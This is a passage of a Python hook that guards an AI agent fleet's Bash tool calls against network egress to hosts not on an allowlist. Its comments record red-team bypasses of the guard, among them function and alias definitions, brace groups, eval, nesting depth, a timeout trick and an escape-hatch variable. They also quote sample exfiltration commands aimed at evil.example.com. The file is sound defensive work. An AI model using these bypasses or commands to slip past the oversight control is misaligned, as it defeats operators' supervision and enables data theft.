    """The inline script text of an interpreter one-liner, or None when it runs a file."""
    flags = _INLINE_FLAGS_BY_FAMILY.get(name, set())
    i = start + 1
    n = len(words)
    while i < n:
        w = words[i]
        if w.redirect:
            i += 1
            continue
        t = w.text
        if t in flags:
            # An inline flag with nothing after it is a malformed command whose script we cannot
            # see; unresolved is the fail-closed direction and costs nothing (it does not run).
            return words[i + 1] if i + 1 < n else Word("", True, False, False)
        if t.startswith("-"):
            i += 1
            continue
        return None  # first non-flag operand is a FILE -> out of scope
    return None


def _module_flag_text(seg, name):
    """Text of any `-M`/`-m` (etc, per family) module-load flags in the segment, space-joined."""
    prefixes = _MODULE_FLAG_PREFIXES_BY_FAMILY.get(name)
    if not prefixes:
        return ""
    return " ".join(w.text for w in seg if not w.redirect and w.text.startswith(prefixes))


def _script_targets(script_text):
    """Hosts named inside an interpreter one-liner that already showed network intent."""
    out = []
    for m in re.finditer(r"""[A-Za-z][A-Za-z0-9+.\-]*://[^\s'"`)\],]+""", script_text):
        out.append(m.group(0))
    for m in _DEV_NET_RX.finditer(script_text):
        out.append(m.group(1))
    # Host arguments that are not URLs: connect(("host", 80)), TCPSocket.new('host', 80), and the
    # name-resolution helpers. The resolvers are here rather than excluded because a DNS lookup IS
    # a network operation and a known exfiltration channel -- but with the host extracted it gets
    # JUDGED (an allowlisted name passes) instead of producing a fail-closed refusal with no
    # target, which is what 225 corpus invocations of a plain hostname lookup got.
    for m in re.finditer(
            r"""(?:connect\w*|gethostbyname|gethostbyaddr|getaddrinfo|getfqdn)\s*\(\s*\(?\s*"""
            r"""['"]([^'"]+)['"]""", script_text):
        out.append(m.group(1))
    for m in re.finditer(r"""TCPSocket\.new\(\s*['"]([^'"]+)['"]""", script_text):
        out.append(m.group(1))
    return out


def _has_net_marker(text):
    low = text.lower()
    return any(marker in low for marker in _NET_MARKERS)


# ---------------------------------------------------------------------------------------------
# Step 3b: shell function / alias DEFINITIONS carrying network intent in the SAME command string
# (RedHat delta finding on 18055f83, card 4ed64b20, comment 13365).
#
# `f(){ curl -s "$1"; }; f https://x` and `alias c=curl; c -s https://x` both measured rc=0 with
# ZERO log lines. The tokenizer above treats `(` `)` `{` `}` as word-breaking punctuation (see
# _SEPARATORS): `{` itself becomes the "command name" of the function-body segment, so neither
# `curl` there nor the call site (`f`/`c`, not a known command name) is ever examined by
# _judge_segment_body. Fixed the same way as every other indirection this file already refuses to
# guess through (the `-K`/`--resolve`/`--config` axis): if the DEFINITION names a network-capable
# command anywhere in its body/value, the definition itself is a finding, independent of what
# literal argument the call site happens to use -- because that argument is decided by a LATER
# segment this per-definition check does not try to thread through positional parameters.
#
# STATED LIMIT, NOT CLOSED (same honesty as the module docstring's SCOPE section): a function or
# alias DEFINED in an earlier Bash tool call and used in a later one is invisible to this or any
# text-level check -- this hook judges one command string at a time and carries no memory of a
# prior call's shell state. Closing that gap needs a network-level control (per-agent egress
# firewall/proxy), not a smarter parser; see docs/bash-egress-guard.md.
_FUNC_DEF_RX = re.compile(
    r"(?:\bfunction\s+[A-Za-z_][A-Za-z0-9_]*\s*(?:\(\s*\))?|"
    r"\b[A-Za-z_][A-Za-z0-9_]*\s*\(\s*\))\s*\{"
)


def _find_brace_body(cmd, open_idx):
    """Index just past the `}` matching the `{` at cmd[open_idx], honouring quotes."""
    depth, i, n = 0, open_idx, len(cmd)
    while i < n:
        c = cmd[i]
        if c == "\\" and i + 1 < n:
            i += 2
            continue
        if c == "'":
            j = cmd.find("'", i + 1)
            i = n if j < 0 else j + 1
            continue
        if c == '"':
            j = i + 1
            while j < n and cmd[j] != '"':
                j += 2 if cmd[j] == "\\" else 1
            i = n if j >= n else j + 1
            continue
        if c == "{":
            depth += 1
            i += 1
            continue
        if c == "}":
            depth -= 1
            i += 1
            if depth == 0:
                return i
            continue
        i += 1
    return n


def _find_function_bodies(cmd):
    """Body text of every `name() { ... }` / `function name [()] { ... }` definition in cmd."""
    bodies = []
    for m in _FUNC_DEF_RX.finditer(cmd):
        brace_idx = m.end() - 1  # the '{' the regex matched
        end = _find_brace_body(cmd, brace_idx)
        bodies.append(cmd[brace_idx + 1:max(brace_idx + 1, end - 1)])
    return bodies


# ---------------------------------------------------------------------------------------------
# Step 3c: BARE (anonymous) brace groups -- `{ curl -s http://evil; }` with no preceding
# `name()`/`function name`. (WhiteHat F1 follow-up on card 35dc6dbe, LOW.)
#
# tokenize() does not put `{`/`}` in _SEPARATORS (see that constant's own comment): a leading `{`
# ends up as an ordinary Word, so _command_name reads "{" as the command name and the real command
# behind it (curl, in this example) is never reached by _judge_segment_body -- ALLOWED, and in
# log-only mode written with ZERO log lines, exactly like running outside any guard at all.
# Reproduced: `{ curl -s http://evil.example.com/exfil; }` under BASH_EGRESS_GUARD=enforce exits 0.
#
# This is deliberately a SEPARATE scan from _find_function_bodies/_FUNC_DEF_RX, not a tweak to
# _SHELL_KEYWORDS: making "{" skippable in _command_name was tried before (see the _SHELL_KEYWORDS
# comment) and reverted, because it made a NAMED function's body ALSO match as an ordinary segment
# -- a second, non-hatch-aware finding for the same curl, on top of the one _find_function_bodies
# already emits for the definition. The regex below only matches a `{` that opens a command
# (preceded by `;`/newline/`|`/`&`/`(`/start-of-string, never by `)`), which is exactly the shape a
# `name(){` or `function name {` definition's brace never has -- so the two scans cannot double-fire
# on the same body.
#
# UNLIKE a function body, a bare group's command and its literal target are BOTH right there in the
# same text -- there is no unresolved call-site argument to be conservative about. So the body is
# handed to a full recursive analyse(), not the name/marker-only _looks_network_capable() the
# function-def path uses: `{ curl -H @- -s http://localhost:3420/api/kanban; }` is this fleet's own
# dominant idiom (96.7% of the corpus's network calls are localhost, see the module docstring) and
# must come back with ZERO findings, not a blanket "hides a network command" block.
#
# Card 7e01b349 (RedHat F1b on fcd8b794/14102): the punctuation-only lookbehind missed a `{` that
# opens a command LIST position reached through a shell keyword instead of punctuation --
# `if true; then { curl ...; }; fi`, `for x; do { curl ...; }; done`, `else { curl ...; }`,
# `! { curl ...; }`, `time { curl ...; }` were all ALLOW because "then "/"do "/"else "/"! "/"time "
# precede the brace, not `;`/newline/`|`/`&`/`(`. Reproduced and fixed by also accepting a `{`
# preceded by one of those keywords (word boundary, so e.g. a variable literally named `thething`
# does not false-match).
#
# Card 89ccf629 (RedHat R1 follow-up on 7e01b349, comment 15353): three more ALLOW gaps in the
# same class, named in that follow-up.
#
# (1) `if { curl ...; }; then` -- the brace sits in the IF CONDITION itself, directly after the
# literal word "if", which the keyword list above never included (it has "elif" but not "if" --
# a plain oversight, not a deliberate exclusion: an if-condition brace is structurally identical
# to the while/until-condition brace already covered). Added "if" to the keyword alternation.
#
# (2) `case x in x) { curl ...; };; esac` -- a bare `)` ends a case PATTERN here, but a bare `)`
# ALSO ends a function DEFINITION's empty parameter list (`f(){ ... }` / `f( ) { ... }`), which
# this scan must never match (see the big comment above _SHELL_KEYWORDS -- that double-fire was
# already tried and reverted once, because `_find_function_bodies`/`_looks_network_capable`
# already covers a function body on its own, hatch-aware path). The two `)` shapes are told apart
# by what sits immediately before them: a function-def's is always `(` with nothing but optional
# whitespace between (`_FUNC_DEF_RX`'s own `\(\s*\)`), so `(?<!\()` on the character directly
# before `)` excludes the single-space-or-less case (`f()`, `f( )`) that covers the overwhelming
# majority of real function definitions. A function-def written with MORE than one space inside
# empty parens (`f(  )`) is not excluded by this one-character lookbehind and would still be
# treated as a case-pattern opener -- a known, deliberately accepted gap (that shape is vanishingly
# rare in real shell code, and the worst outcome is a harmless duplicate finding for the same
# command via two paths, never a missed one: see `_looks_network_capable`'s own recursion into
# bare-brace bodies for why a double-match here is noise, not a false ALLOW).
#
# (3) `coproc { curl ...; }` (anonymous coprocess) -- the brace sits directly after the literal
# word "coproc", so it is handled the same way as `if`/`then`/etc: added to the keyword
# alternation. The NAMED form (`coproc NAME { ... }`, where NAME is an arbitrary identifier) is
# NOT covered -- the brace there follows an arbitrary word, not a fixed keyword, and distinguishing
# it from any other NAME-then-brace shape needs its own, separate lookbehind; left open (the
# anonymous form is the documented, canonical usage, and the only one covered by this card's own
# acceptance list).
_BARE_GROUP_OPEN_RX = re.compile(
    r"(?:\A|[;\n|&(]|\b(?:if|then|do|else|elif|while|until|time|coproc)\b|(?<!\S)!|(?<!\()\))\s*\{(?=\s)")


def _find_bare_brace_group_bodies(cmd):
    """Body text of every anonymous `{ ...; }` command group in cmd (not a function/alias def)."""
    bodies = []
    for m in _BARE_GROUP_OPEN_RX.finditer(cmd):
        brace_idx = m.end() - 1  # the '{' the regex matched (lookahead does not consume it)
        end = _find_brace_body(cmd, brace_idx)
        bodies.append(cmd[brace_idx + 1:max(brace_idx + 1, end - 1)])
    return bodies


def _looks_network_capable(text):
    """True if TEXT's own command name is a direct-network command, or an interpreter one-liner
    carrying a network marker, anywhere among its top-level or nested segments. Used for function
    bodies and alias values: a positive here makes the DEFINITION itself a finding, regardless of
    whether a literal target can be resolved, because the real target is decided by a call site
    this per-definition check does not simulate (see the _FUNC_DEF_RX comment above)."""
    try:
        segments, nested = tokenize(strip_heredoc_bodies(text))
    except Exception:
        return True  # unparseable body: fail-closed, same exception boundary as everywhere else
    for seg in segments:
        name, idx = _command_name(seg)
        if name is None:
            continue
        if name in DIRECT_NET:
            return True
        if name in INTERPRETERS:
            script = _interpreter_script(seg, idx, name)
            if script is not None:
                marker_text = script.text
                module_flags = _module_flag_text(seg, name)
                if module_flags:
                    marker_text = f"{module_flags} {marker_text}"
                if _has_net_marker(marker_text) or _DEV_NET_RX.search(marker_text):
                    return True
        for w in seg:
            if _DEV_NET_RX.search(w.text):
                return True
    for sub in nested:
        if _looks_network_capable(sub):
            return True
    # Card 7e01b349 (RedHat NO-GO on 80c80706, F1b): a bare brace group NESTED INSIDE a function
    # body -- `f() { { curl "$1"; }; }` -- was invisible here. The body text handed in is
    # `{ curl "$1"; }`; tokenize() has no separator for `{`, so its own "command name" reads as
    # the literal word "{" (see _find_bare_brace_group_bodies's own docstring for why that is true
    # of this tokenizer generally), and the curl behind it was never reached by the segment loop
    # above. Measured pre-fix: `f() { { curl "$1"; }; }; f https://evil.example.com/k` passed with
    # zero findings. Reusing the dedicated bare-group finder (already proven correct for the
    # top-level/nested-substitution case in analyse()) closes the same gap here.
    for brace_body in _find_bare_brace_group_bodies(text):
        if _looks_network_capable(brace_body):
            return True
    return False


class Finding:
    __slots__ = ("kind", "command", "targets", "reason")

    def __init__(self, kind, command, targets, reason):
        self.kind = kind          # EXTERNAL (denied) or UNKNOWN
        self.command = command
        self.targets = targets
        self.reason = reason


def _judge_targets(name, target_words, opaque, allowed, findings):
    if opaque:
        findings.append(Finding(UNKNOWN, name, [],
                                "a cel egy kulso fajlbol/konfigbol jon, ezt a hook nem latja"))
        return
    if not target_words:
        # `curl --help`, `wget --version`, `nc -h`: network-capable command, no target, no call.
        return
    for w in target_words:
        text = w.text
        host, resolvable = _target_host(text)
        if not resolvable:
            findings.append(Finding(UNKNOWN, name, [text.replace(UNRESOLVED, "$?")],
                                    "a cel HOSTJA valtozoban/behelyettesitesben van"))
            continue
        if host is None:
            continue  # not a target shape at all (a stray operand)
        verdict = classify_host(host, allowed)
        if verdict in (LOCAL, EXTERNAL):
            continue
        if verdict == UNKNOWN:
            findings.append(Finding(UNKNOWN, name, [text], "a celbol nem fejtheto ki hostnev"))
        else:
            findings.append(Finding(EXTERNAL, name, [text],
                                    f"kulso cel, nincs az allowlistan: {host}"))
    return


def _judge_hostport_command(name, words, start, allowed, findings):
    """nc / ncat / netcat / telnet / socat: the host sits among the operands."""
    targets = []
    i = start + 1
    n = len(words)
    while i < n:
        w = words[i]
        if w.redirect or (w.text.startswith("-") and not w.unresolved):
            i += 1
            continue
        targets.append(w)
        i += 1
    if not targets:
        return
    for w in targets:
        if UNRESOLVED in w.text.split("/", 1)[0]:
            findings.append(Finding(UNKNOWN, name, [w.text.replace(UNRESOLVED, "$?")],
                                    "a cel HOSTJA valtozoban/behelyettesitesben van"))
            return
        text = w.text
        if text.isdigit():
            continue  # the port operand
        if name == "socat" and ":" in text:
            text = text.split(":", 1)[1] if text.split(":", 1)[0].upper() in (
                "TCP", "TCP4", "TCP6", "UDP", "UDP4", "UDP6", "OPENSSL", "SOCKS4") else text
        host = _host_of(text)
        verdict = classify_host(host, allowed)
        if verdict in (LOCAL, EXTERNAL):
            return
        if verdict == UNKNOWN:
            findings.append(Finding(UNKNOWN, name, [w.text], "a celbol nem fejtheto ki hostnev"))
        else:
            findings.append(Finding(EXTERNAL, name, [w.text],
                                    f"kulso cel, nincs az allowlistan: {host}"))
        return


def analyse_segment(seg, allowed, findings, depth=0, hatch=None):
    """Judge ONE simple command. Any error here is caught by the caller and becomes fail-closed
    FOR THIS SEGMENT ONLY -- never an exception out of the hook (verdict point 6).

    Card 18055f83 HIGH-1 (RedHat NO-GO, comment 13312): a segment carrying the ALLOW_ENV hatch
    used to return HERE, before anything was appended to `findings` OR anywhere else -- so using
    the hatch left zero trace in log mode and in enforce mode alike. It is still judged normally
    into a throwaway list so `hatch` (when the caller wants it) receives what the bypassed call
    actually targeted; that list is NEVER merged into `findings`, so the hatch still always wins
    the verdict -- only now the use of it is recorded."""
    if _has_allow_hatch(seg):
        if hatch is not None:
            shadow = []
            _judge_segment_body(seg, allowed, shadow, depth, hatch)
            name, _ = _command_name(seg)
            hatch.extend(shadow if shadow else
                         [Finding(HATCH, name or "<parancs>", [], "BASH_EGRESS_ALLOW hasznalva")])
        return
    _judge_segment_body(seg, allowed, findings, depth, hatch)


def _judge_segment_body(seg, allowed, findings, depth, hatch=None):
    name, idx = _command_name(seg)
    if name is None:
        return

    # /dev/tcp and /dev/udp: the target is in a redirect, not an operand, and the "command" may be
    # anything (`exec`, `cat`, a bare `>`). Checked on every segment for that reason.
    for w in seg:
        m = _DEV_NET_RX.search(w.text)
        if m:
            host = m.group(1)
            if UNRESOLVED in host:
                findings.append(Finding(UNKNOWN, "/dev/tcp", [host.replace(UNRESOLVED, "$?")],
                                        "a /dev/tcp cel valtozoban van"))
            else:
                verdict = classify_host(_host_of(host), allowed)
                if verdict not in (LOCAL, EXTERNAL):
                    findings.append(Finding(
                        UNKNOWN if verdict == UNKNOWN else EXTERNAL, "/dev/tcp", [host],
                        "kulso /dev/tcp cel" if verdict != UNKNOWN else "feloldhatatlan /dev/tcp cel"))
        elif w.redirect and UNRESOLVED in w.text and "/dev/" in w.text:
            findings.append(Finding(UNKNOWN, "/dev/tcp", ["$?"],
                                    "a /dev/tcp cel valtozoban van"))

    if name == "curl":
        targets, opaque = _operands_after(
            seg, idx + 1, _CURL_VALUE_FLAGS, _CURL_TARGET_FLAGS, _CURL_OPAQUE_FLAGS)
        _judge_targets(name, targets, opaque, allowed, findings)
        return
    if name == "wget":
        targets, opaque = _operands_after(
            seg, idx + 1, _WGET_VALUE_FLAGS, _WGET_TARGET_FLAGS, _WGET_OPAQUE_FLAGS)
        _judge_targets(name, targets, opaque, allowed, findings)
        return
    if name in DIRECT_NET:
        _judge_hostport_command(name, seg, idx, allowed, findings)
        return
    if name == "eval":
        # Card 7e01b349 (RedHat NO-GO on 80c80706, F1b): `eval` was not handled at all -- its
        # operand is bash CODE (eval concatenates its arguments with a space and executes the
        # result), so `eval "curl -s http://evil.example.com/exfil"` and
        # `eval '{ curl -s http://evil.example.com/exfil; }'` both passed with zero findings,
        # same as `bash -c` would have if SHELLS didn't special-case it (see that branch below).
        # Fixed the same way: hand the joined operand text back into analyse() at depth+1, so a
        # bare-group curl inside the eval'd string is also caught by that recursive pass.
        parts = [w.text for w in seg[idx + 1:] if not w.redirect]
        if parts:
            findings.extend(analyse(" ".join(parts), allowed, depth=depth + 1, hatch=hatch))
        return
    if name in INTERPRETERS:
        script = _interpreter_script(seg, idx, name)
        if script is None:
            return  # running a FILE: out of scope, stated in the docstring
        if name in SHELLS:
            # `bash -c "curl https://x"` is a COMMAND STRING, not a program in a language whose
            # network API we could look for -- marker-matching it would find nothing and wave the
            # curl straight through. It gets re-analysed as what it is.
            #
            # A body that carries an expansion is re-analysed ANYWAY, placeholder and all, rather
            # than refused wholesale: `nohup bash -c "cd /x && bash suite.sh $FILES"` is 1,530
            # corpus invocations with no network command in it at all, and refusing it would be
            # fail-closed with no network intent to justify it (verdict 5a).
            findings.extend(analyse(script.text, allowed, depth=depth + 1, hatch=hatch))
            return
        # VERDICT 5a, THE SINGLE MOST LOAD-BEARING BRANCH IN THIS FILE. 551,816 interpreter calls
        # in the corpus show no network API at all. If fail-closed keyed on "interpreter" rather
        # than on demonstrated network intent, this line is where half a million legitimate
        # commands would die. No marker -> not in scope -> not examined for a target.
        #
        # Card 284b44c4: the marker text also carries any -M/-m module-load flag (perl), because the
        # network capability's name can live there instead of in the -e body.
        marker_text = script.text
        module_flags = _module_flag_text(seg, name)
        if module_flags:
            marker_text = f"{module_flags} {marker_text}"
        if not (_has_net_marker(marker_text) or _DEV_NET_RX.search(marker_text)):
            return
        found = _script_targets(script.text)
        if not found:
            findings.append(Finding(UNKNOWN, name, [],
                                    "halozati hivas az egysorosban, de a cel nem literal"))
            return
        for t in found:
            host = _host_of(t)
            verdict = classify_host(host, allowed)
            if verdict in (LOCAL, EXTERNAL):
                continue
            if verdict == UNKNOWN:
                findings.append(Finding(UNKNOWN, name, [t], "a celbol nem fejtheto ki hostnev"))
            else:
                findings.append(Finding(EXTERNAL, name, [t],
                                        f"kulso cel, nincs az allowlistan: {host}"))
        return


def analyse(raw, allowed, depth=0, hatch=None):
    """All findings for a whole Bash command string. `hatch`, when given, receives one Finding per
    ALLOW_ENV-hatched segment anywhere in the command (including nested `bash -c` bodies and
    substitutions) -- see analyse_segment's docstring for why this is a separate channel from the
    return value."""
    findings = []
    if depth > 3:
        # Card 7e01b349 (RedHat F1b on fcd8b794/14102): a nesting chain this deep (substitution OR
        # bare-brace-group, both recurse through this same guard) is pathological either way, but
        # returning EMPTY here was fail-OPEN -- `{ { { { curl ...; } ... } ... } ... }` at 4+ levels
        # came back with zero findings, same as running outside the guard entirely. A command this
        # deeply nested has no legitimate shape in this fleet's corpus (the measured cases are all
        # adversarial depth-padding to walk past the limit), so stopping the recursion now emits a
        # finding instead of silently dropping it.
        return [Finding(UNKNOWN, "<nesting>", [],
                        "a beagyazas (helyettesites vagy { } csoport) melysege meghaladja az "
                        "elemzesi hatart, fail-closed")]
    try:
        segments, nested = tokenize(strip_heredoc_bodies(raw))
    except Exception:
        # The EXCEPTION BOUNDARY of verdict point 6: an unparseable command is fail-closed for
        # ITSELF, and the hook returns normally so the pipeline is untouched.
        return [Finding(UNKNOWN, "<parse>", [], "a parancs nem elemezheto")]
    for seg in segments:
        try:
            analyse_segment(seg, allowed, findings, depth, hatch)
        except Exception as exc:  # noqa: BLE001 - deliberate: one segment's failure, not the hook's
            findings.append(Finding(UNKNOWN, "<segment>", [],
                                    f"elemzesi hiba, fail-closed erre a parancsra: {type(exc).__name__}"))

    # Card 4ed64b20 (RedHat delta on 18055f83): function/alias DEFINITIONS, see _looks_network_capable.
    # Hatch-aware like every other finding: if BASH_EGRESS_ALLOW=1 appears anywhere at this level,
    # these go to the SAME hatch channel instead of blocking, so the escape route stays symmetric.
    hatched_here = any(_has_allow_hatch(seg) for seg in segments)

    def _emit(kind_name, why):
        if hatched_here:
            if hatch is not None:
                hatch.append(Finding(HATCH, kind_name, [], why))
            return
        findings.append(Finding(UNKNOWN, kind_name, [], why))

    for body in _find_function_bodies(raw):
        if _looks_network_capable(body):
            _emit("<fuggveny-definicio>",
                  "a fuggveny torzse halozati parancsot rejt, a hivasi hely donti el a tenyleges "
                  "celt, amit ez a hook nem lat")
    for body in _find_bare_brace_group_bodies(raw):
        # Full recursive judgment (localhost-aware), not the conservative name/marker-only check
        # the function-def path uses -- see the finder's own docstring for why that is correct
        # here and not there. depth + 1 keeps the existing recursion guard (depth > 3) in force.
        findings.extend(analyse(body, allowed, depth + 1, hatch))
    for seg in segments:
        name, idx = _command_name(seg)
        if name != "alias":
            continue
        for w in seg[idx + 1:]:
            if w.redirect or not _ASSIGN_RX.match(w.text):
                continue
            value = w.text.split("=", 1)[1]
            if _looks_network_capable(value):
                _emit("<alias-definicio>",
                      "az alias halozati parancsra mutat, a hivasi hely donti el a tenyleges "
                      "celt, amit ez a hook nem lat")

    for sub in nested:
        findings.extend(analyse(sub, allowed, depth + 1, hatch))
    return findings


# ---------------------------------------------------------------------------------------------
# Logging. The log is the whole point of the grace period: it is what tells an operator whether
# enforce is safe to switch on.
#
# Card c1dee01d (Beacon redaction-corpus diff, delta round): this used to be a hand-picked SUBSET
# of activity_memory_capture.py's own pattern list, maintained as a second copy -- which is exactly
# how it drifted (CYBERED NO-GO 43854 F-1/F-2): JWT, AKIA, DB-URL passwords and labelled
# key=value pairs (PGPASSWORD=, MYSQL_PWD=, GITHUB_TOKEN=, X-Api-Key:, Cookie:, ...) were redacted
# by the activity hook but leaked here, because this file never had those rules at all. Now both
# files import the SAME list from secret_redact_lib.py -- see that module for the full per-pattern
# rationale, including the delta-round fixes (bare `-p`/`-u` anchored to the commands that
# actually use them that way, `--proxy-user`/`-U`, case-insensitive `AUTHORIZATION:`, bounded
# PEM/Digest-Hawk-AWS4 captures, anchored npm_/hf_, expanded `xox[abeposr]-`).
# Card c1dee01d delta round 8 (CYBERSEC 43969 B-1c): the plain pattern-list loop moved into
# secret_redact_lib.redact() itself, because the Digest/Hawk/AWS4 auth-param-list step needs
# shell-quote-state tracking a flat regex list cannot express -- see that module. Keeping a
# second, independent loop here would have had to duplicate that step (or omit it), reopening
# the exact drift risk this module exists to close (CYBERED 43854 F-2).
# Round 12 (MIKROB-DONTES 44041): the generic key=value rule now intentionally differs from
# activity_memory_capture.py's on one point (see secret_redact_lib.py's own comment) -- this
# hook's pattern list and redact() call both use the 'egress' variant explicitly.
_REDACT_PATTERNS = secret_redact_lib.SECRET_PATTERNS_EGRESS


def _redact(cmd):
    return secret_redact_lib.redact(cmd, "<redacted>", "egress")


def _resolve_agent(payload):
    """Caller-agent label for the log line (card 18055f83). See the import comment above for why
    this delegates to ledger_lib rather than re-deriving it: a fail-closed import still falls
    back to the old env-only lookup, so a missing/broken ledger_lib degrades the LOG QUALITY, not
    the guard's own blocking behaviour."""
    if ledger_lib is not None:
        try:
            agent = ledger_lib.agent_id_from_payload(payload)
            if agent:
                return agent
        except Exception:
            pass
    return os.environ.get("MARVEEN_AGENT_ID") or os.environ.get("CLAUDE_AGENT_ID") or ""


def log_finding(mode, findings, cmd, agent="", path=None, hatch=False):
    p = Path(path) if path else LOG_PATH
    line = json.dumps({
        "ts": time.strftime("%Y-%m-%dT%H:%M:%S%z"),
        "mode": mode,
        "agent": agent,
        # Card 18055f83 HIGH-1: marks a line written for an ALLOW_ENV hatch use (main()'s separate
        # `hatch` list), as opposed to an ordinary finding -- a hatch use is ALWAYS logged, in both
        # modes, never gates on whether it would have blocked.
        "hatch": hatch,
        # CYBERED 43902 F-finding 2: `targets` carries the raw target word (e.g. the full curl/wget
        # URL), which is where URL-userinfo credentials (`https://user:PASS@host/...`) and query
        # tokens (`?token=...`) actually live -- the top-level `command` field above is redacted,
        # but a target string is not the same text and was never run through `_redact` itself.
        #
        # Truncate to 8192 chars BEFORE calling `_redact`, not just the final `[:4000]` after it
        # (card c1dee01d delta round 3, CYBERSEC 43912 F-1): `_redact` runs every pattern in
        # `secret_redact_lib.SECRET_PATTERNS_EGRESS` over the WHOLE string, so feeding it an unbounded
        # command let a 100 KB+ padded command push `_redact`'s own runtime past the 10s PreToolUse
        # hook timeout -- and `main()` calls `log_finding` (hence `_redact`) BEFORE the `exit(2)`
        # that actually blocks the call, so a hook killed on timeout never reaches that exit at
        # all (Claude Code treats a timed-out hook as non-blocking). Cutting the input to a fixed
        # bound makes every pattern's worst case bounded by that same fixed size, independent of
        # how long the real command is; the final `[:4000]` is kept too, since redaction can only
        # shrink or hold length, never grow it past the input bound.
        "findings": [{"kind": f.kind, "cmd": f.command,
                      "targets": [_redact(t[:8192])[:4000] for t in f.targets], "why": f.reason}
                     for f in findings],
        "command": _redact(cmd[:8192])[:4000],
    }, ensure_ascii=False)
    try:
        # 0600 because the line can still carry an internal URL or a path. The file is created by
        # THIS process, so its mode is ours to set -- unlike a shell redirect, where the calling
        # shell creates the file first and our umask never applies.
        fd = os.open(str(p), os.O_WRONLY | os.O_APPEND | os.O_CREAT, 0o600)
        with os.fdopen(fd, "a", encoding="utf-8") as fh:
            fh.write(line + "\n")
    except Exception:
        pass  # a guard that cannot write its log must still let the fleet work


def _message(mode, findings):
    """The refusal text shown to whatever session is blocked. Card 18055f83 HIGH-1 (RedHat NO-GO,
    comment 13312): this used to also name BASH_EGRESS_ALLOW=1 and BASH_EGRESS_GUARD=off, which
    taught a hijacked session the exact bypass from the very message that was supposed to stop it.
    The only path this names now is the allowlist file, an operator-only grant -- not something the
    blocked session can act on by itself. The hatch still exists (now logged, see log_finding), it
    is just no longer advertised here."""
    lines = [
        "BASH-EGRESS-GUARD: ez a parancs halozati hivast tartalmaz, aminek a celja nem localhost "
        "es nincs az allowlistan (vagy egyaltalan nem feloldhato).",
        "",
    ]
    for f in findings[:5]:
        tgt = ", ".join(f.targets) if f.targets else "(nincs literal cel)"
        lines.append(f"  {f.command}: {tgt}  --  {f.reason}")
    lines += [
        "",
        "Ha a cel legitim kulso szolgaltatas, vedd fel az allowlistra (verziokovetett fajl, "
        f"ujrainditas nem kell): {ALLOWLIST_PATH}",
        "",
        "FONTOS: ez koltseg-noveles, nem garancia. ssh/git/npm/docker es a fajlbol futtatott "
        "interpreter-szkriptek NEM esnek a hatokorbe -- reszletek a scripts/hooks/"
        "bash-egress-guard.py fejleceben es a docs/bash-egress-guard.md-ben.",
    ]
    return "\n".join(lines)


def main():
    mode = (os.environ.get(MODE_ENV) or "").strip().lower()
    if mode == "off":
        sys.exit(0)
    if mode not in ("enforce", "log"):
        mode = "log"  # the shipping default: observe first, block later

    try:
        payload = json.load(sys.stdin)
    except Exception:
        sys.exit(0)  # unreadable ENVELOPE: we do not know this is even a Bash call
    if not isinstance(payload, dict) or (payload.get("tool_name") or "") != "Bash":
        sys.exit(0)
    ti = payload.get("tool_input") or {}
    raw = ti.get("command") if isinstance(ti, dict) else None
    if not isinstance(raw, str) or not raw.strip():
        sys.exit(0)

    hatch = []
    try:
        findings = analyse(raw, load_allowlist(), hatch=hatch)
    except Exception as exc:  # noqa: BLE001 - the hook itself must never raise (verdict point 6)
        findings = [Finding(UNKNOWN, "<guard>", [],
                            f"a guard hibara futott, fail-closed erre a parancsra: {type(exc).__name__}")]

    agent = _resolve_agent(payload)
    # Card 18055f83 HIGH-1: a hatch use is ALWAYS logged, in both modes, independent of whether
    # `findings` is empty -- it must never piggyback on the ordinary "nothing to log" early exit
    # below, or using the hatch would once again leave zero trace.
    if hatch:
        log_finding(mode, hatch, raw, agent=agent, hatch=True)

    if not findings:
        sys.exit(0)

    log_finding(mode, findings, raw, agent=agent)
    if mode != "enforce":
        sys.exit(0)
    sys.stderr.write(_message(mode, findings) + "\n")
    sys.exit(2)


if __name__ == "__main__":
    main()
